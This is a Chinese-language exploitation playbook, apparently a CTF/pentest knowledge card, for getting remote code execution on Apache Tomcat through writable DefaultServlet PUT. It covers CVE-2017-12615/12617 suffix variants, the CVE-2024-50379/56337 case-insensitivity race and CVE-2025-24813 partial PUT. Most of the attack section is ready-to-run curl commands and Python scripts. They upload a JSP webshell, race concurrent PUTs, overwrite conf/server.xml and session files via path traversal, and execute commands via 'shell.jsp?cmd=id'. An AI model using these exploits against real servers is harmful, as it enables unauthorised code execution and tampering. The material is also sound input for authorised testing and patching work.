---
title: Tomcat 写文件 RCE（DefaultServlet PUT / 部分 PUT / 大小写绕过）
categories: ["web"]
topics: ["DefaultServlet readonly", "HTTP PUT 上传 JSP", "CVE-2017-12615", "CVE-2024-50379", "CVE-2025-24813", "JspServlet 编译缓存"]
signals: ["Apache-Coyote", "readonly", "Allow: PUT", "partial PUT", "Content-Range", "1.jsp%20"]
load_when: 目标是 Tomcat 且响应头/OPTIONS 提示可写，或需要验证 PUT 上传 JSP、部分 PUT 覆盖文件、大小写绕过时
---

# Tomcat 写文件 RCE

> **适用版本**：Tomcat 7.0.0–7.0.79（CVE-2017-12615）、9.0 线（CVE-2017-12617）、9.0.0.M1–9.0.97 / 10.1.0-M1–10.1.33 / 11.0.0-M1–11.0.1（CVE-2024-50379、CVE-2024-56337）、11.0.0-M1–11.0.2 / 10.1.0-M1–10.1.34 / 9.0.0.M1–9.0.98（CVE-2025-24813）
> **最后更新**：2026-12-06
> **覆盖**：`DefaultServlet` 的 `readonly` 前置条件、PUT 写 JSP 与 Windows 后缀变体、大小写不敏感文件系统的 TOCTOU、部分 PUT 的临时文件路径等价、`JspServlet` 编译缓存落点、版本指纹
> **参考**：Tomcat 官方 `security-11/10/9` 公告、NVD、`conf/web.xml` 原始内容；manager 部署见 `web-tomcat-manager.md`，路径规范化绕过见 `web-springboot-security-path-bypass.md`

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：`Server: Apache-Coyote/1.1` 或 `X-Powered-By: JSP/x.y`；`OPTIONS` 响应 `Allow` 含 `PUT`；能直接 `PUT` 一个小文件且能 `GET` 回来。注意：**DefaultServlet 的 PUT 默认被 `readonly=true` 挡住**，能 GET 到刚 PUT 的文件才算真正可写。

```bash
curl -sI http://t/ | grep -iE 'server|x-powered-by'
curl -si -X OPTIONS http://t/ | grep -iE '^(allow|public)'
curl -si -X PUT http://t/probe.txt --data 'hello' | head -3
curl -s http://t/probe.txt
curl -si -X PUT http://t/probe2.txt -H 'Content-Range: bytes 0-4/10' --data 'hello' | head -3
curl -s -o /dev/null -w '%{http_code}\n' http://t/PROBE.TXT    # 大小写不敏感探测
curl -s -o /dev/null -w '%{http_code}\n' http://t/probe.txt/   # 尾斜杠变体
curl -si http://t/manager/html | head -3                       # manager 是否暴露（详见 web-tomcat-manager.md）
curl -si http://t/nonexistent -H 'Accept: text/html' | grep -i tomcat
```

现象→推断：

| 现象 | 推断 |
| --- | --- |
| `PUT /probe.txt` 返回 403，`GET` 也 404 | `readonly` 为默认 true，写面关闭 |
| `PUT` 返回 201/204 且 `GET` 能读回 | `readonly=false`，可直接写 JSP |
| `PUT /1.jsp` 返回 409/403，但 `PUT /1.jsp%20` 成功 | 扩展名黑名单可用 Windows 后缀变体绕过（CVE-2017-12615 家族） |
| `PROBE.TXT` 能读到 `probe.txt` | 大小写不敏感文件系统（Windows/macOS），CVE-2024-50379 前提成立 |
| 带 `Content-Range` 的 PUT 覆盖了已有文件 | 部分 PUT 生效，CVE-2025-24813 面 |
| `GET /1.jsp` 返回编译错误页 | 文件已落盘且被 JspServlet 接手，改内容即可执行 |
| `PUT` 直接返回 405 | 该 context 未映射 DefaultServlet 或用了自定义 servlet |
| `Server` 含 `Apache-Coyote` 但封装在 nginx 后 | 直连 Tomcat 端口的可能性需先确认（`Host` 与端口探测） |

## 核心知识点

### 1. `DefaultServlet` 与 `readonly`

Tomcat 9 的 `conf/web.xml` 原文（默认全局配置）：

```xml
<servlet>
  <servlet-name>default</servlet-name>
  <servlet-class>org.apache.catalina.servlets.DefaultServlet</servlet-class>
  <init-param><param-name>debug</param-name><param-value>0</param-value></init-param>
  <init-param><param-name>listings</param-name><param-value>false</param-value></init-param>
  <load-on-startup>1</load-on-startup>
</servlet>
```

**`readonly` 未出现在默认 web.xml 中**，即取类内默认 true：`doPut`/`doDelete` 在只读时返回 403（Tomcat 9 对 PUT 的典型响应是 `403` 或 `405`，取决于版本与 `readonly` 组合，需实测）。要打开写面，运维必须显式加 `readonly=false`——这正是 CVE-2017-12615/12617、CVE-2024-50379、CVE-2025-24813 共同的前置条件。写入落点是该 context 的 docBase（默认 `webapps/<app>`），所以「能写 + 能访问」两步都成立才可利用。

### 2. CVE-2017-12615 / CVE-2017-12617：写 JSP 与 Windows 后缀变体

NVD 原文（CVE-2017-12615，CVSS 8.1）：「When running Apache Tomcat 7.0.0 to 7.0.79 on Windows with HTTP PUTs enabled (e.g. via setting the readonly initialisation parameter of the Default to false) it was possible to upload a JSP file to the server via a specially crafted request」。修复 7.0.81。

关键点是「**Tomcat 判定的扩展名**」与「**Windows 落盘后的文件名**」不一致：

- Tomcat 侧：请求路径若以 `.jsp` 结尾，会被映射到 `JspServlet`，PUT 走不到 DefaultServlet；于是攻击者让路径看起来不是 `.jsp`。
- Windows 落盘：尾部空格、尾部点、`::$DATA`（NTFS 备用数据流）、尾斜杠在创建文件时被规范化掉，最终文件名又变回 `1.jsp`。

于是 `PUT /1.jsp%20`（%20 解码成尾空格）、`PUT /1.jsp/`、`PUT /1.jsp::$DATA` 都能在磁盘上得到 `1.jsp`，而后续 `GET /1.jsp` 由 JspServlet 编译执行。9.0 线同源问题为 CVE-2017-12617（9.0.0.M1–9.0.0，修复 9.0.1；8.5/8.0/7.0 分线同修，区间以公告为准）。

### 3. CVE-2024-50379：大小写不敏感文件系统上的 TOCTOU

公告原文（Tomcat 11/10/9 security 页，Important，2024-12-17 公开）：DefaultServlet 写开启（`readonly` 非默认值 false）**且** 文件系统大小写不敏感时，若并发「读」与「上传」同一文件，Tomcat 的大小写检查被绕过，上传文件被当作 JSP 处理 → RCE。受影响 11.0.0-M1–11.0.1、10.1.0-M1–10.1.33、9.0.0.M1–9.0.97；修复 11.0.2 / 10.1.34 / 9.0.98（commit cc7a98b5、684247ae）。

机制：写文件前 Tomcat 会判断「是否以 .jsp 结尾、是否已存在同名不同大小写的文件」，检查与真正写入之间存在时间窗；并发请求让检查对象与实际落盘对象不同名（例如 `x.JSP` 与 `x.jsp` 指向同一 inode）。

### 4. CVE-2024-56337：修复不完整，还要关 JVM 的规范化缓存

同受影响区间、同修复版本（11.0.2 / 10.1.34 / 9.0.98）。官方说明：50379 的缓解在部分 JVM 上不充分，需要：

- Java 8 / Java 11：必须显式加 `-Dsun.io.useCanonCaches=false`（该属性默认 `true`，缓存会掩盖大小写差异）；
- Java 17：该属性默认已是 `false`，若显式设置则必须为 `false`；
- Java 21 起该属性与相关缓存已被移除，无需额外配置。

**注意**：部分公开分析把前提写成「`sun.jnu.encoding` 非 UTF-8」，官方公告写的是 `sun.io.useCanonCaches`；前者是否构成独立前提需实测。配置项名字写错会直接导致复现失败。

### 5. CVE-2025-24813：部分 PUT 的路径等价

NVD 摘要（CVSS 9.8）：Path Equivalence「file.Name」导致 RCE / 信息泄露 / 向已上传文件注入内容。原始部分 PUT 实现把用户给出的文件名里的路径分隔符替换为 `.` 生成临时文件（例如 `a/b` → `a.b`）。前置条件组合：

1. DefaultServlet 写开启（默认关闭）；
2. 部分 PUT 默认开启（`readonly=false` 时随写面一起生效）；
3. 敏感目录是公开上传目录的子目录，或使用 Tomcat 文件式 session 持久化的默认存储位置；
4. 存在可用的反序列化链。

满足后可读敏感文件、往上传文件注入恶意内容（如配合 session 文件），甚至 RCE。修复 11.0.3 / 10.1.35 / 9.0.99。

### 6. `JspServlet`：编译缓存与落点

同一份 `conf/web.xml` 里 jsp servlet 的 init-param 含 `fork=false`、`xpoweredBy=false`；`development` 未在默认文件中出现（由 JspServlet 代码决定，不同版本默认不同，需实测）。语义：

- `development=true`：每次请求检查 JSP 源文件时间戳，变动则重编译；配合 `modificationTestInterval`/`checkInterval` 控制检查频率。
- `fork=true`：用外部 `javac` 子进程编译；`fork=false` 在当前 JVM 内编译（上传的 JSP 直接进当前类加载器）。
- 编译产物落在 `$CATALINA_BASE/work/Catalina/localhost/<app>/org/apache/jsp/`（`.java` 与 `.class`），只有 `development=false` 且缓存未失效时才复用旧 class——所以「改了 JSP 但行为没变」通常是因为缓存。

### 7. 指纹与编码细节

- 默认错误页与响应头会暴露 `Apache-Coyote/1.1`；`Server` 可被 `server=` 属性或前置 nginx 覆盖。
- 旧版 Tomcat 接受超长 UTF-8 形式 `%c0%ae%c0%ae/` 表示 `../`（绕过规范化），新版本拒绝（需实测具体版本）。
- 含 `;` 的矩阵参数（如 `/1.jsp;x=y`）在部分版本被当作路径参数剥离，可作为另一种「扩展名错觉」变体。
- Windows 与 Linux 的核心差异在「落盘时是否规范化杂音字符」：Linux 上 `1.jsp%20` 会真的创建 `1.jsp `（带空格，JspServlet 不认），所以 CVE-2017-12615 明确限定 Windows。

## 攻击链与解题流程

### Step 1 确认是 Tomcat 且写面已开

**目的**：排除「只是 Spring Boot 内嵌 Tomcat + 默认 readonly」。
**命令**：

```bash
curl -sI http://t/
curl -si -X OPTIONS http://t/ | grep -i '^allow'
curl -si -X PUT http://t/probe.txt -d 'x' | head -3
curl -s -o /dev/null -w '%{http_code}\n' http://t/probe.txt
```

**失败分支**：PUT 返回 403/405 且 GET 400/404 → 写面关闭，转向 manager 部署（`web-tomcat-manager.md`）、AJP（`web-tomcat-ajp-ghostcat.md`）或应用层上传点。

### Step 2 判断文件系统与大小写行为

**目的**：决定用后缀变体还是并发绕过。
**命令**：

```bash
curl -s -o /dev/null -w 'lower=%{http_code} ' http://t/probe.txt
curl -s -o /dev/null -w 'upper=%{http_code}\n' http://t/PROBE.TXT
curl -si -X PUT http://t/JSPROBE.txt -d 'x' | head -2
curl -s -o /dev/null -w '%{http_code}\n' http://t/jsprobe.txt
```

**失败分支**：大小写严格区分 → 走 Step 3 的后缀变体；否则可尝试 Step 5 的并发窗口。

### Step 3 用后缀变体把 `.jsp` 落到磁盘

**目的**：让 Tomcat 判定「不是 jsp」而 Windows 落盘后「就是 jsp」。
**命令**：

```bash
for p in 'shell.jsp%20' 'shell.jsp/' 'shell.jsp::$DATA' 'shell.jsp;.txt'; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -X PUT "http://t/$p" --data-binary @shell.jsp.txt)
  echo "$p -> $code"
done
```

**失败分支**：全部 403/409 → 该版本已修复后缀变体，改 Step 5 并发或 Step 4 部分 PUT。

### Step 4 部分 PUT 覆盖已有敏感文件

**目的**：往已存在文件（如 session 文件、上传目录内的静态资源）注入内容。
**命令**：

```bash
curl -si -X PUT http://t/../../conf/server.xml -H 'Content-Range: bytes 0-9/10' -d 'PAYLOADXYZ'
# 或用绝对路径式的分隔符替换点：a/b 会在临时文件中变成 a.b
curl -si -X PUT http://t/up/../sess/session.ser -H 'Content-Range: bytes 0-9/10' -d 'PAYLOADXYZ'
```

**失败分支**：返回 400/404/409 → 目标路径不在可写 docBase 内或被规范化拦截。

### Step 5 并发窗口写 JSP（大小写不敏感 + 未升级）

**目的**：对 CVE-2024-50379/56337 环境在检查与写入之间切换目标。
**命令**：

```bash
# 两个 URL 指向同一 inode（大小写不敏感 FS），并发让检查看到 .JSP、写入落到 .jsp
for i in $(seq 1 50); do
  curl -s -o /dev/null -X PUT http://t/sh.JSP --data-binary @shell.jsp.txt &
  curl -s -o /dev/null -X PUT http://t/sh.jsp --data-binary @shell.jsp.txt &
done; wait
curl -s -o /dev/null -w '%{http_code}\n' http://t/sh.jsp
```

**失败分支**：目标已打补丁或 JVM 未按要求配置 `sun.io.useCanonCaches` → 请求稳定落到 `.JSP`，JspServlet 不处理，RCE 不成立。

### Step 6 访问并验证执行

**目的**：确认落点可执行。
**命令**：

```bash
curl -s "http://t/shell.jsp?cmd=id"
```

**失败分支**：返回 404 → 文件未落盘或落点不在 docBase；返回 500 编译错误 → 文件在但 JSP 语法/编码有问题（如换行被吞）。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `PUT /1.jsp%20` | Windows + readonly=false | 尾空格落盘时被去掉，得到 `1.jsp` |
| `PUT /1.jsp/` | 同上 | 尾斜杠让 Tomcat 认作目录，Windows 创建同名文件 |
| `PUT /1.jsp::$DATA` | NTFS 卷 | 备用数据流语法被规范化成主文件 |
| `PUT /1.jsp;.txt` | 部分版本 | 矩阵参数被剥离，扩展名判定与实际不一致 |
| 大小写并发 PUT | 大小写不敏感 FS + 未升级 | CVE-2024-50379 的 TOCTOU 窗口 |
| 部分 PUT 覆盖 | readonly=false，默认开启 | `Content-Range` 只写区间，配合分隔符替换成 `.` 的临时文件（CVE-2025-24813） |
| 写 session 文件 | 文件式 `PersistentManager` 默认路径 | 覆盖后触发 `ObjectInputStream` 反序列化 |
| 写 `WEB-INF/web.xml` | 有写权限且可重启 | 篡改映射后加载自定义 servlet |
| `%c0%ae` 超长 UTF-8 | 旧版本 | 用超长编码表示 `../` 越过 docBase |
| 直接 `PUT` 到 `ROOT` | docBase 为 `webapps/ROOT` | 落点即可用路径访问，无需子目录 |
| `DELETE` 后重建 | 写面开启 | 先删同名只读文件再 PUT，绕过已存在检查 |

## 工具与脚本模板

依赖与版本：

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl | 8.x | PUT/部分 PUT/并发 | `--data-binary` 保留换行 |
| Python | 3.10+ | 批量变体与并发 | 标准库 `http.client`/`threading` |
| ffuf | 2.1+ | 变体路径枚举 | 自带 `%20`、`/` 编码字典 |
| Burp Suite | 2024+ | 部分 PUT 与竞态复现 | Turbo Intruder 做并发窗口 |
| ysoserial | 0.0.6 | 写 session 后的反序列化验证 | 需与目标 JDK 版本匹配 |

脚本一：PUT 写面与变体批量探测：

```python
import http.client, sys

HOST = sys.argv[1]                    # 127.0.0.1:8080
BODY = b'<% out.print("pwn"); %>'
CANDS = ["x.txt", "x.jsp", "x.jsp%20", "x.jsp/", "x.jsp::$DATA", "x.jsp;.txt", "X.JSP"]

def put(path, body=BODY, headers=None):
    c = http.client.HTTPConnection(HOST, timeout=6)
    c.request("PUT", "/" + path, body=body, headers=headers or {})
    r = c.getresponse(); r.read(); return r.status

def get(path):
    c = http.client.HTTPConnection(HOST, timeout=6)
    c.request("GET", "/" + path); r = c.getresponse(); r.read(); return r.status

for cand in CANDS:
    p = put(cand)
    probe = cand.replace("%20", "").replace("::$DATA", "").rstrip("/")
    print(f"{cand:16} PUT={p:3} GET({probe})={get(probe)}")
```

脚本二：部分 PUT 与并发窗口（仅授权环境）：

```python
import http.client, sys, threading

HOST = sys.argv[1]
PATH_LOWER, PATH_UPPER = "/sh.jsp", "/sh.JSP"
BODY = b'<% out.print("pwn"); %>'

def put(path):
    try:
        c = http.client.HTTPConnection(HOST, timeout=5)
        c.request("PUT", path, body=BODY,
                  headers={"Content-Range": f"bytes 0-{len(BODY)-1}/{len(BODY)}"})
        c.getresponse().read()
    except Exception as e:
        print("err", path, e)

ts = [threading.Thread(target=put, args=(p,))
      for _ in range(30) for p in (PATH_LOWER, PATH_UPPER)]
[t.start() for t in ts]; [t.join() for t in ts]

c = http.client.HTTPConnection(HOST, timeout=6)
c.request("GET", PATH_LOWER); r = c.getresponse()
print("final GET", PATH_LOWER, r.status, r.read(80))
```

要点：`Content-Range` 必须与 body 长度自洽，否则被 416/400 拒绝；并发线程数受目标 `maxThreads` 限制，过高会触发 503 噪音。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把「443/WAF 允许 PUT」当写面 | 返回 405 | 必须看到 PUT 后能 GET 回来 |
| 忘了 `readonly` 默认 true | 一直 403，以为无洞 | 查 `conf/web.xml` 与 context 的 `readonly` |
| 在 Linux 上套 Windows 变体 | `1.jsp%20` 真创建带空格文件 | 用 `curl -s /1.jsp` 验证是否被 JspServlet 接手 |
| 忽略大小写不敏感前提 | 并发跑不出结果 | 先测 `PROBE.TXT` 能否读到 `probe.txt` |
| `sun.io.useCanonCaches` 拼错 | 补丁绕过失败 | Java 8/11 必须显式 `=false` |
| 以为 CVE-2025-24813 默认可利用 | 复现失败 | 需写开启 + 部分 PUT + 目录/反序列化链三件套 |
| 落点不在 docBase | jsp 已写但 404 | 确认 docBase（`webapps/<app>`）与访问路径映射 |
| `development=false` 导致改了不生效 | 仍是旧输出 | 删 work 下的编译产物或设 `development=true` |
| JSP 被吞换行 | 500 编译错误 | 用 `--data-binary`，别用 `-d` 的 @file |
| 以为有 AJP 就一定 RCE | 端口通但无 read 属性 | AJP 需 `secretRequired` 与 `read` 目标（见 ghostcat 卡） |
| 目录列表当写面 | 只看到 `listings=true` 列表 | listing 只读，写要 `readonly=false` |

## 进阶方向

- `PersistentManager`/`FileStore` 的 session 文件格式与反序列化链选择（`web-hessian-deserialization.md`）。
- `Host`/`Context` 级 `DefaultServlet` 覆盖（`conf/context.xml` 里重定义 `readonly`）带来的「全局只读但应用可写」错配。
- PUT 写入 `WEB-INF/classes` 后的类加载时机（`reloadable`、`autoDeploy`）。
- Tomcat 与前置反代的路径规范化分歧（nginx `merge_slashes`、解码顺序），与 `%c0%ae` 家族的组合。
- 部分 PUT 在 `Content-Range` 之外的实现差异（`multipart` PUT、`Expect: 100-continue`）。

## 参考来源

- [Apache Tomcat 11 安全公告（CVE-2024-50379 / CVE-2024-56337 / CVE-2025-24813）](https://tomcat.apache.org/security-11.html)（访问于 2026-12-06）
- [Apache Tomcat 10 安全公告](https://tomcat.apache.org/security-10.html)（访问于 2026-12-06）
- [Apache Tomcat 9 安全公告（CVE-2017-12617 等）](https://tomcat.apache.org/security-9.html)（访问于 2026-12-06）
- [NVD: CVE-2017-12615](https://nvd.nist.gov/vuln/detail/CVE-2017-12615)（访问于 2026-12-06）
- [NVD: CVE-2025-24813](https://nvd.nist.gov/vuln/detail/CVE-2025-24813)（访问于 2026-12-06）
- [NVD: CVE-2024-50379](https://nvd.nist.gov/vuln/detail/CVE-2024-50379)（访问于 2026-12-06）
- [Tomcat 9 文档：Default Servlet](https://tomcat.apache.org/tomcat-9.0-doc/default-servlet.html)（访问于 2026-12-06）
- [Tomcat 9 文档：Jasper 配置（development/fork/checkInterval）](https://tomcat.apache.org/tomcat-9.0-doc/jasper-howto.html)（访问于 2026-12-06）
